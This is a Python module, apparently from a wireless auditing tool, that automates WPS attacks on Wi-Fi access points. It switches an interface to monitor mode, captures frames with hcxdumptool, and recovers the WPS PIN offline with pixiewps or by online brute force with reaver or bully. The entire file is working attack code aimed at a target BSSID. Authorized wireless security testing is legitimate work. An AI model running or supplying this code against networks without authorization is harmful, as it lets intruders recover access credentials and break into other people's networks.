"""WPS attacks: Pixie Dust (offline PIN recovery) and WPS PIN brute force.

Pixie dust flow:
  1. put interface in monitor mode (root) and set the AP channel
  2. hcxdumptool captures WPS/EAPOL frames for N seconds
  3. hcxpcaptool/hcxpcapngtool converts the capture
  4. pixiewps recovers the WPS PIN offline (no handshake needed)

PIN brute force flow:
  reaver (preferred) or bully attacks the WPS state machine online.
"""

import re
import shutil
import time

from .. import runner
from ..config import TMP_DIR

PIN_RE = re.compile(r"WPS\s+PIN[:\s]+'?(\d{7,8})'?", re.IGNORECASE)
PIN_FOUND_RE = re.compile(r"PIN\s+(?:found|recovered)[:\s]+'?(\d{7,8})'?", re.IGNORECASE)


def _extract_pin(text: str):
    for regex in (PIN_RE, PIN_FOUND_RE):
        m = regex.search(text or "")
        if m:
            return m.group(1)
    return None


# -- monitor mode management --------------------------------------------------

def ensure_monitor(app, iface: str) -> bool:
    session = app.session
    if iface in app.mon_interfaces:
        return True
    if not app.caps.get("root"):
        session.event(
            f"monitor: no root access - cannot force monitor mode on {iface} "
            "(attacks will likely fail; try an external adapter)", "WARN")
        return False

    steps = [
        ["ip", "link", "set", iface, "down"],
        ["iw", "dev", iface, "set", "type", "monitor"],
        ["ip", "link", "set", iface, "up"],
    ]
    failed = []
    for cmd in steps:
        res = runner.run(cmd, timeout=10)
        if not res.ok:
            failed.append(" ".join(cmd))
    if failed:
        session.event("monitor: some setup steps failed: " + "; ".join(failed), "WARN")

    res = runner.run(["iw", "dev", iface, "info"], timeout=8)
    combined = (res.out + res.err).lower()
    if "monitor" in combined:
        app.mon_interfaces.append(iface)
        session.event(f"monitor: {iface} switched to monitor mode", "OK")
        return True

    # last-resort fallback via iwconfig
    if shutil.which("iwconfig"):
        runner.run(["iwconfig", iface, "mode", "monitor"], timeout=8)
        res = runner.run(["iw", "dev", iface, "info"], timeout=8)
        if "monitor" in (res.out + res.err).lower():
            app.mon_interfaces.append(iface)
            session.event(f"monitor: {iface} switched to monitor mode (iwconfig)", "OK")
            return True

    session.event(f"monitor: could not enable monitor mode on {iface}", "WARN")
    return False


def restore_monitor(app, iface: str):
    if iface not in app.mon_interfaces:
        return
    for cmd in (
        ["ip", "link", "set", iface, "down"],
        ["iw", "dev", iface, "set", "type", "managed"],
        ["ip", "link", "set", iface, "up"],
    ):
        runner.run(cmd, timeout=10)
    try:
        app.mon_interfaces.remove(iface)
    except ValueError:
        pass
    app.session.event(f"monitor: {iface} restored to managed mode", "OK")


def set_channel(app, iface: str, channel: int):
    res = runner.run(["iw", "dev", iface, "set", "channel", str(channel)], timeout=8)
    return res.ok


# -- pixie dust ----------------------------------------------------------------

def pixie_dust(app, bssid: str, channel: int, iface: str, seconds=None):
    session = app.session
    seconds = seconds or int(app.config.get("attack", "pixie_capture_seconds", 60))
    session.section(f"ATTACK: PIXIE DUST (capture {seconds}s)")
    session.kv("pixie_target", bssid)
    session.kv("pixie_channel", channel)

    if not shutil.which("hcxdumptool"):
        session.event("pixie: hcxdumptool missing - run setup (menu 9)", "WARN")
        session.finding("pixie", "FAILED: hcxdumptool not installed")
        return None

    if ensure_monitor(app, iface):
        set_channel(app, iface, channel)

    workdir = TMP_DIR / f"pixie_{int(time.time())}"
    workdir.mkdir(parents=True, exist_ok=True)
    capfile = workdir / "capture.pcapng"

    # 1) capture
    cmd = ["hcxdumptool", "-i", iface, "-o", str(capfile), "--enable_error_fixtures"]
    session.event("pixie: capturing frames ... (Ctrl+C to stop early)")
    code, cancelled, _ = runner.run_stream(
        cmd, timeout=seconds,
        on_line=lambda ln: session.tool_line(ln),
    )
    if cancelled:
        session.event("pixie: capture stopped early by user", "WARN")
    if not capfile.exists() or capfile.stat().st_size == 0:
        session.finding("pixie", f"FAILED: no capture for {bssid}")
        return None
    session.event(f"pixie: captured {capfile.stat().st_size} bytes", "OK")

    # 2) convert capture -> pixiewps input (.ess)
    essfile = workdir / "pixie.ess"
    converted = False
    if shutil.which("hcxpcaptool"):
        res = runner.run(["hcxpcaptool", "-o", str(essfile), str(capfile)], timeout=60)
        if res.ok and essfile.exists():
            converted = True
    if not converted and shutil.which("hcxpcapngtool"):
        # newer hcxtools: emit wps-relevant hashes, pixiewps can consume .ess
        res = runner.run(["hcxpcapngtool", "-o", str(essfile), str(capfile)], timeout=60)
        if res.ok and essfile.exists():
            converted = True
    if not converted:
        session.event("pixie: conversion tool failed/missing - "
                      "fallback: run WPS PIN attack (reaver) instead", "WARN")
        session.finding("pixie", f"PARTIAL: capture done for {bssid}, no converter")
        return None

    # 3) recover PIN offline
    if not shutil.which("pixiewps"):
        session.event("pixie: pixiewps missing - install via setup or use "
                      "WPS PIN attack (reaver)", "WARN")
        session.finding("pixie", f"PARTIAL: converted capture for {bssid}")
        return None

    session.event("pixie: running pixiewps (offline recovery) ...")
    code, cancelled, tail = runner.run_stream(
        ["pixiewps", "-e", str(essfile)], timeout=300,
        on_line=lambda ln: session.tool_line(ln),
    )
    output = "\n".join(tail)
    pin = _extract_pin(output)
    if pin:
        session.finding("wps", f"PIXIE DUST: recovered PIN {pin} for {bssid}")
        session.kv(f"pixie_pin_{bssid}", pin)
        session.event(f"pixie: WPS PIN recovered: {pin}", "OK")
        return pin
    session.event("pixie: no PIN recovered from this capture "
                  "(AP may be immune / lockout)", "WARN")
    session.finding("pixie", f"NO PIN: capture incomplete for {bssid}")
    return None


# -- WPS PIN brute force --------------------------------------------------------

def wps_pin(app, bssid: str, channel: int, iface: str,
            engine: str = "auto", timeout: int = 0):
    """Online WPS PIN brute force. timeout=0 -> run until cancelled."""
    session = app.session
    session.section("ATTACK: WPS PIN BRUTE FORCE")
    session.kv("wps_target", bssid)

    use_reaver = engine in ("auto", "reaver") and shutil.which("reaver")
    use_bully = engine in ("auto", "bully") and shutil.which("bully")
    if not use_reaver and not use_bully:
        session.event("wps: neither reaver nor bully installed - run setup (menu 9)",
                      "WARN")
        session.finding("wps", "FAILED: no brute force engine installed")
        return None

    if ensure_monitor(app, iface):
        set_channel(app, iface, channel)

    delay = int(app.config.get("attack", "reaver_delay", 1))
    if use_reaver:
        cmd = ["reaver", "-i", iface, "-b", bssid, "-c", str(channel),
               "-vv", "-d", str(delay)]
        session.event("wps: reaver attacking ... (Ctrl+C to stop)")
    else:
        cmd = ["bully", "-c", str(channel), "-d", "3", bssid, iface]
        session.event("wps: bully attacking ... (Ctrl+C to stop)")

    code, cancelled, tail = runner.run_stream(
        cmd, timeout=(timeout or None),
        on_line=lambda ln: session.tool_line(ln),
    )
    output = "\n".join(tail)
    pin = _extract_pin(output)
    if pin:
        session.finding("wps", f"PIN BRUTEFORCE: recovered PIN {pin} for {bssid}")
        session.kv(f"wps_pin_{bssid}", pin)
        session.event(f"wps: WPS PIN recovered: {pin}", "OK")
        return pin
    if cancelled:
        session.event("wps: stopped by user before PIN recovery", "WARN")
    else:
        session.event("wps: finished without recovering a PIN "
                      "(WPS disabled / locked / pixie-immune?)", "WARN")
    session.finding("wps", f"NO PIN: brute force ended for {bssid}")
    return None
